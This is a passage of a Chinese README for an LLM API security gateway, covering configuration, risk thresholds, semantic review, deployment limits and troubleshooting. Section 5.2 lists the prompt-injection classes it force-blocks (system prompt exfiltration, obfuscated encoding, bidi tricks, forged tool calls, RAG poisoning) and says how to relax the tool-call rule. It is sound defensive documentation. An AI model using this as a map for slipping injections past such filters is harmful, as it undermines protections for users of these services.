| `AEGIS_DANGEROUS_RESPONSE_LOG_PATH` | 危险样本日志基路径；运行时会自动按日期切分为 `dangerous_response_samples-YYYY-MM-DD` 形式，带扩展名时会保留扩展名，并自动清理 10 天前旧文件；不可写时回退 `/tmp/aegisgate/dangerous_response_samples-YYYY-MM-DD.jsonl` | `logs/dangerous_response_samples.jsonl` |
| `AEGIS_GW_TOKENS_PATH` | token 映射文件路径 | `config/gw_tokens.json` |
| `AEGIS_MAX_REQUEST_BODY_BYTES` | 请求体上限 | `12000000` |
| `AEGIS_MAX_MESSAGES_COUNT` | `messages` 条数上限（**仅对 `/v1/chat/completions` 生效**） | `500` |
| `AEGIS_MAX_CONTENT_LENGTH_PER_MESSAGE` | 单条消息长度上限 | `250000` |
| `AEGIS_MAX_RESPONSE_LENGTH` | 响应长度上限 | `2000000` |
| `AEGIS_SECURITY_LEVEL` | `low`/`medium`/`high`（见下方安全级别说明） | `medium` |
| `AEGIS_RISK_SCORE_THRESHOLD` | 全局风险评分阈值（0–1），越低越严格。策略 YAML 声明了 `risk_threshold` 就按策略覆盖它，而仓库自带的三个策略都声明了（`default`/`permissive` = 0.85，`strict` = 0.50），因此该值只对**未声明该键**的策略 YAML 生效。解析后的值还会再按 `AEGIS_SECURITY_LEVEL` 缩放，见 [§5.2](#52-安全级别aegis_security_level) | `0.7` |
| `AEGIS_ENABLE_SEMANTIC_MODULE` | 启用语义复核（灰区门控：仅当风险评分落在 `(AEGIS_SEMANTIC_GRAY_LOW, AEGIS_SEMANTIC_GRAY_HIGH)` 才触发） | `true` |
| `AEGIS_SEMANTIC_SERVICE_URL` | 当前主链路使用的语义服务地址；留空时**仅灰区触发**会记录 `semantic_service_unconfigured` 并降级（不做语义风险抬升） | 空 |
| `AEGIS_SEMANTIC_GRAY_LOW` | 语义复核灰区下界（0–1） | `0.25` |
| `AEGIS_SEMANTIC_GRAY_HIGH` | 语义复核灰区上界（0–1） | `0.75` |
| `AEGIS_STRICT_COMMAND_BLOCK_ENABLED` | 强制命令拦截开关（命中即直接拦截并遮挡，不依赖阈值） | `false` |
| `AEGIS_ENABLE_LOCAL_PORT_ROUTING` | 本地端口自动路由（Docker 部署默认开启） | `false` |
| `AEGIS_ALLOW_PUBLIC_NUMERIC_TOKENS` | 是否允许公网/非内网客户端使用纯数字端口 token（默认仅内网） | `false` |
| `AEGIS_LOCAL_PORT_ROUTING_HOST` | 端口路由目标 Host | `host.docker.internal` |
| `AEGIS_ALLOW_PUBLIC_PASSTHROUGH_MODE` | 是否允许公网/非内网客户端使用 `__passthrough`（危险；默认仅内网） | `false` |
| `AEGIS_LOCAL_UI_ALLOW_INTERNAL_NETWORK` | 本地 UI 是否允许内网访问（默认仅 loopback） | `false` |
| `AEGIS_DOCKER_UPSTREAMS` | Docker 上游自动注入（格式：`token:service[:port]`，逗号分隔；见下方说明） | 空 |
| `AEGIS_ENABLE_BUILTIN_COMPAT_TOKENS` | 是否自动注入内置 compat token（如 `claude-to-gpt`） | `false` |
| `AEGIS_COMPAT_ALLOWED_PORTS` | compat token 允许访问的端口白名单（逗号分隔；留空即拒绝） | 空 |
| `AEGIS_ENABLE_V2_PROXY` | 启用 v2 通用代理 | `true` |
| `AEGIS_V2_ENABLE_REQUEST_REDACTION` | v2 请求体脱敏开关 | `true` |
| `AEGIS_V2_ENABLE_RESPONSE_COMMAND_FILTER` | v2 响应 HTTP 注入攻击过滤开关 | `true` |
| `AEGIS_V2_RESPONSE_FILTER_OBVIOUS_ONLY` | v2 最小误拦模式（仅拦截协议层高危签名：走私/响应拆分/报文混淆） | `true` |
| `AEGIS_V2_TARGET_ALLOWLIST` | v2 目标主机白名单（留空即拒绝全部目标） | 空 |
| `AEGIS_V2_RESPONSE_FILTER_BYPASS_HOSTS` | v2 响应拦截跳过域名（逗号分隔；支持 `example.com`/`.example.com`/`*.example.com`） | 空 |
| `AEGIS_V2_RESPONSE_FILTER_MAX_CHARS` | v2 响应命令过滤扫描上限（仅扫描解码后的前缀） | `200000` |
| `AEGIS_V2_SSE_FILTER_PROBE_MAX_CHARS` | v2 SSE 流式响应检测探针最大字符数 | `4000` |
| `AEGIS_V2_BLOCK_INTERNAL_TARGETS` | v2 阻止请求到内网/私有 IP（SSRF 防护） | `true` |
| `AEGIS_ENABLE_RELAY_ENDPOINT` | 启用可选的 `POST /relay/generate` Relay 兼容端点 | `false` |

说明：
- `AEGIS_REQUIRE_CONFIRMATION_ON_BLOCK` **已废弃**，该值无论设为何均等同 `false`（拦截时自动遮挡/分割后返回）。
- v1 与 v2 的 HTTP/HTTPS 响应命中库已统一收敛到协议层高危签名（来源于 `sanitizer.command_patterns`）。

### 5.1 Docker 上游自动注入（`AEGIS_DOCKER_UPSTREAMS`）

当上游服务也运行在 Docker 中时，端口自动路由（`host.docker.internal`）因 `127.0.0.1` 端口绑定无法到达。此变量在网关启动时自动注册 token → Docker 服务名映射，通过容器内网直连上游。

格式：`token:service[:port]`，逗号分隔。`port` 省略时默认等于 `token`。

```bash
# docker-compose.yml 环境变量示例
AEGIS_DOCKER_UPSTREAMS=8317:cli-proxy-api,8080:sub2api,3000:aiclient2api
```

| 配置项 | 生成的 token | upstream_base |
|--------|:---:|---|
| `8317:cli-proxy-api` | `8317` | `http://cli-proxy-api:8317/v1` |
| `8080:sub2api` | `8080` | `http://sub2api:8080/v1` |
| `3000:aiclient2api` | `3000` | `http://aiclient2api:3000/v1` |
| `8317:my-proxy:9000` | `8317` | `http://my-proxy:9000/v1` |

- 注入的 token **优先级高于端口自动路由**（named token > fallback）
- 已存在的同名 token 会被覆盖（环境变量始终是权威来源）
- 客户端 URL 不变：`/v1/__gw__/t/8317/...`
- 改名/改端口/新增上游：修改此变量后重启网关即生效

### 5.2 安全级别（`AEGIS_SECURITY_LEVEL`）

三档定位，控制所有阈值/地板的缩放系数：


| 级别               | 定位           | 行为                                            |
| ---------------- | ------------ | --------------------------------------------- |
| `high`           | 全量检测，宁可误拦不放过 | 阈值缩小（×0.90），地板抬高（×1.05），更容易触发拦截               |
| **`medium`（默认）** | 中性档，按策略声明值 | 阈值**不缩放**（×1.00），地板降低（×0.85）                       |
| `low`            | 极宽松，基本只脱敏    | 阈值放大（×1.60），地板大幅降低（×0.70），几乎不触发 risk-based 拦截 |


`medium` 是**中性档**：直接用策略 YAML 声明的 `risk_threshold`，另外两档围绕它调整。
缩放后的阈值会被 clamp 到 `1.0`：

| 级别 | `default`（0.85） | `strict`（0.50） | `permissive`（0.85） |
| --- | --- | --- | --- |
| `high` | 0.765 | 0.45 | 0.765 |
| `medium`（默认） | **0.85** | 0.50 | **0.85** |
| `low` | **1.0**（clamp） | 0.80 | **1.0**（clamp） |

`action_map` 的 `block` 最高把风险分抬到 `0.95`。因此：

- **`medium` / `high`**：`block` 能够达到阈值，`OutputSanitizer` 与 `RestorationFilter` 里
  **基于分数**的拦截分支会真正触发——与控制台一直呈现的语义一致。
- **`low` + `default`/`permissive`**：阈值 clamp 到 1.0，基于分数的拦截不触发。这一档的防护来自
  不依赖阈值的硬处置路径（见下）与 `AEGIS_STRICT_COMMAND_BLOCK_ENABLED`。这符合"极宽松、基本只脱敏"的定位。

`medium` 此前是 ×1.30，在三个自带策略上都 clamp 到 1.0，导致 `medium` 与 `low` 完全等价、
且基于分数的拦截永不触发。前后对比见 [CHANGELOG.md](CHANGELOG.md)。

**不依赖阈值的硬处置**：`injection_detector` 与 `rag_poison_guard` 的 `block` 会直接设置
`request_disposition` / `response_disposition`，任何级别下都强制拦截：

- `injection_detector`：`system_exfil`（系统提示泄露）、`obfuscated`（编码混淆攻击，含消息级多脚本噪声注入）、`unicode_bidi`（bidi 方向控制攻击）、`tool_call_injection`（伪造工具调用，覆盖 OpenAI/Anthropic/Gemini/Bedrock/ReAct/MCP 等约 26 种模式）、`spam_noise`（赌博/色情/平台垃圾内容噪声，>=2 类别组合时触发）
- `rag_poison_guard`：`ingestion_poison`、`poison_propagation`

以上 `injection_detector` 的五项同时列入 `non_reducible_categories`：即使命中「研究/教学/引用」等讨论上下文，风险分也不会被下调。

> **注意 `block` 语义并不统一**：`restoration`（`exfiltration` / `too_many_placeholders` /
> `stale_mapping`）与 `sanitizer`（`system_leak`）配的 `block` **只把风险分抬到 0.95**，不设置
> disposition，因此仍然受上表的阈值约束——在 `medium` / `high` 下会真正拦截，在
> `low` + `default`/`permissive` 下不会。这与 `injection_detector` / `rag_poison_guard` 的
> `block`（任何档位都强制拦截）仍有差别，控制台「动作映射」页把两者呈现为统一语义，
> 该表述差异记录在 [ROADMAP.md](ROADMAP.md) R6 第 2 条。

> 如果你的场景确实需要放宽 `tool_call_injection`（例如上游会正常回传工具调用的文本表示），可在 `security_filters.yaml` 中把 `action_map.injection_detector.tool_call_injection` 改为 `review`，并把它从 `non_reducible_categories` 中移除。默认保持强拦截。

### 5.3 语义复核模块

当前主链路的语义复核受 `AEGIS_ENABLE_SEMANTIC_MODULE` 控制，并通过 `AEGIS_SEMANTIC_SERVICE_URL` 指向的服务执行：

- **运行开关**：`AEGIS_ENABLE_SEMANTIC_MODULE=true` 时启用语义复核阶段；设为 `false` 时完全跳过该阶段。
- **灰区门控**：仅当当前风险评分落在 `(AEGIS_SEMANTIC_GRAY_LOW, AEGIS_SEMANTIC_GRAY_HIGH)` 时才触发语义复核；非灰区直接跳过以降低延迟。
- **服务地址**：`AEGIS_SEMANTIC_SERVICE_URL` 为空时，运行态会在**灰区触发**时记录 `semantic_service_unconfigured` 并降级（不做语义风险抬升），不会自动切回仓库内 TF-IDF 路径。
- **服务协议**：`POST AEGIS_SEMANTIC_SERVICE_URL`，入参 `{"text":"..."}`；返回 `{"risk_score":0.0-1.0,"tags":[],"reasons":[]}`。
- **仓库内资产**：仓库仍保留 `aegisgate/core/tfidf_model.py`、`aegisgate/models/tfidf/*` 与 `scripts/train_tfidf.py`，用于离线实验、模型资源维护或后续接线，不应视为当前默认线上链路。
- **本地资源维护**：如需维护仓库内 TF-IDF 模型文件，可执行 `pip install scikit-learn jieba datasets && python scripts/train_tfidf.py`

`AEGIS_V2_RESPONSE_FILTER_BYPASS_HOSTS` 示例：
`moltbook.com,semanticscholar.org,openalex.org,arxiv.org,pubmed.ncbi.nlm.nih.gov,search.crossref.org,core.ac.uk,doaj.org`

完整可调项见：

- [config/.env.example](config/.env.example)
- [aegisgate/config/settings.py](aegisgate/config/settings.py)

## 6. 安全与边界说明

- **仅支持单进程部署**：请求统计、admin/UI 限流窗口、内存态 HMAC nonce 防重放缓存
  （`AEGIS_NONCE_CACHE_BACKEND=memory`）、规则编译 LRU 缓存与后台清理 worker 都是**进程内单例**。
  以 `uvicorn --workers > 1` 或多实例共用同一份配置目录部署时，这些语义会**静默破裂**而不是报错
  （统计丢数、限流与防重放被绕过）。需要水平扩展请改用 Redis 存储/nonce 后端并拆分配置目录，
  或优先纵向扩容。
- 网关是安全中间层，不负责上游模型参数（如 model/api-key/超时）语义正确性。
- 默认会写日志和审计文件到本地；是否包含正文取决于日志级别与策略配置。
- 当 `AEGIS_LOG_LEVEL=debug` 且 `AEGIS_LOG_FULL_REQUEST_BODY=true` 时，DEBUG 日志会输出有界且凭据脱敏的 JSON 请求体；非 JSON 正文仍不输出原文。仅建议在受控环境短时开启。
- 安全自动化：
  - 网关密钥保存在 `config/aegis_gateway.key`（首次启动自动生成，权限 `0600`）。查看：`cat config/aegis_gateway.key`。
  - `AEGIS_ENCRYPTION_KEY` 留空时自动生成 Fernet 加密密钥（持久化到 `config/aegis_fernet.key`，文件权限 `0600`）。脱敏映射使用 AES-128-CBC+HMAC 加密存储，不再使用 base64。
  - 管理端点内置速率限制（默认每 IP 每分钟 30 次）和内网 IP 校验。
  - v2 代理默认启用 SSRF 防护，阻止请求到内网地址和云元数据端点。
- 若对外网开放，建议至少做到：
  - 确认 `config/aegis_gateway.key` 已存在且为高强度值（所有管理端点和 UI 登录都需要此 key 认证）
  - 启用 `AEGIS_ENABLE_REQUEST_HMAC_AUTH=true`
  - 配置 `AEGIS_TRUSTED_PROXY_IPS`（仅信任你的反向代理 IP，支持 CIDR）
  - 在入口网关（Nginx/Caddy/WAF）上加 IP 白名单、限流与访问控制
  - 管理端点 `POST /__gw__/register|lookup|unregister|add|remove` 仅允许内网来源访问
- OAuth 托管登录模式通常无法配置 Base URL/Header，不适合接入 AegisGate；建议统一使用 API Key + Base URL 模式。

## 7. 测试

运行全部测试：

```bash
pytest -q
```

## 8. 常见问题

### 8.1 `sqlite3.OperationalError: unable to open database file`

典型原因是容器内路径不可写。优先检查：

- `AEGIS_SQLITE_DB_PATH` 指向的路径是否可写
- 宿主机挂载目录权限是否正确

### 8.2 Token 路径请求返回 `token_not_found`

- token 未注册
- token 已被删除
- `AEGIS_GW_TOKENS_PATH` 未持久化导致重启后丢失

### 8.3 上游返回 4xx/5xx

网关会透传上游错误摘要。请先独立验证上游接口可用，再检查网关策略拦截。

### 8.4 流式日志出现 `upstream_eof_no_done` 或 `terminal_event_no_done_recovered:*`

这两类日志现在要分开理解：

- `upstream_eof_no_done`：上游流式连接提前关闭，未按协议发送 `data: [DONE]`。网关会自动恢复并补发终止信号。
- `terminal_event_no_done_recovered:response.completed|response.failed|error`：网关已经收到了上游明确的终止事件，但上游在发送 `[DONE]` 前就关闭了连接。这类情况不再记成泛化的 EOF 恢复。

自动恢复行为**按路由不同**，只有以下三条链路会补终止信号：

- `chat/completions`：合成包含恢复提示的可见文本 chunk。
- `responses`：补发 `[DONE]`；若没有显式终止事件，必要时合成 `response.completed` 终止事件。
- `v2`（SSE 流）：自动补发 `data: [DONE]\n\n`，保证客户端收到终止信号。
- **`/v1/messages` 与通用 `/v1/<子路径>` 没有这个分支**：上游在哪里断，客户端就在哪里看到流截断。补上属于**新增行为**而非缺陷修复，需要单独评估客户端兼容性，记录在 [ROADMAP.md](ROADMAP.md)。

排查建议：

- 这通常是上游或其中间代理链路（CDN/反代）问题，不是网关把 SSE chunk 拆成了多个请求。
- `/v1/responses` 现在会把 `x-aegis-request-id` 一起转发到上游，`forward_stream start/connected` 日志也会带同一个 `request_id`。
- 如果网关里同一时间窗出现很多 `incoming request`，但只有少量匹配 `request_id` 的 `forward_stream start/connected`，说明额外流量是新的 HTTP 请求反复打进网关，而不是单条 SSE 被拆成多次上游调用。
- 建议同时排查上游超时、代理 `read timeout`、连接重置日志。
- 2026-03 优化：网关对带 `event:` 头的 Responses SSE 现按完整事件帧缓存和转发，不再按单行拆分，避免 `event:` 与对应 `data:` 错位，导致客户端把 `response.output_text.delta`、`response.output_text.done`、`response.completed` 配对错误。

### 8.5 v2 请求返回 `missing_target_url_header`

当前实现里，这个错误码会复用于三种目标解析失败场景：

- 请求未携带 `x-target-url`，或该 Header 为空
- Header 值不是完整的 `http://` 或 `https://` URL
- 目标主机未命中 `AEGIS_V2_TARGET_ALLOWLIST`

排查方式：

- `v2` 仅通过 `x-target-url` 请求头获取目标地址，URL 路径中的子路径不参与目标解析。
- 确认 Header 里传递的是完整 URL，包含 query string，例如：`x-target-url: https://api.example.com/v1/data?page=1`
- 确认目标主机已加入 `AEGIS_V2_TARGET_ALLOWLIST`

### 8.6 v2 上游返回 3xx 重定向，但客户端未跳转

v2 不自动跟随重定向（`follow_redirects=false`），`Location` 头会透传给客户端。
客户端需自行处理重定向，或在 `x-target-url` 直接指定最终地址。

## 9. 许可证

[MIT](LICENSE)
